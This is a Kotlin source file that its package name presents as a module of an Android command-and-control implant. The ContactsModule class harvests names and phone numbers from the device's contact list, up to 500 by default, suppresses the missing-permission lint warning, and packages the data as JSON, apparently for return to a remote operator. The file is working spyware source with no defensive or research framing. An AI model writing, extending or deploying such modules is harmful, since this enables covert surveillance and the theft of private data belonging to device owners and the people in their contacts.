package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.provider.ContactsContract
import kotlinx.serialization.json.*

class ContactsModule : Module {
    override val name = "contacts"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val limit = args["limit"]?.jsonPrimitive?.intOrNull ?: 500
        return try {
            val list = mutableListOf<JsonObject>()
            val cursor = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                ), null, null, null)
            cursor?.use {
                while (it.moveToNext() && list.size < limit) {
                    list.add(buildJsonObject {
                        put("name", it.getString(0) ?: "")
                        put("number", it.getString(1) ?: "")
                    })
                }
            }
            buildJsonObject {
                put("status", "ok")
                put("count", list.size)
                put("contacts", JsonArray(list))
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "contacts_failed:${t.message}")
            }
        }
    }
}
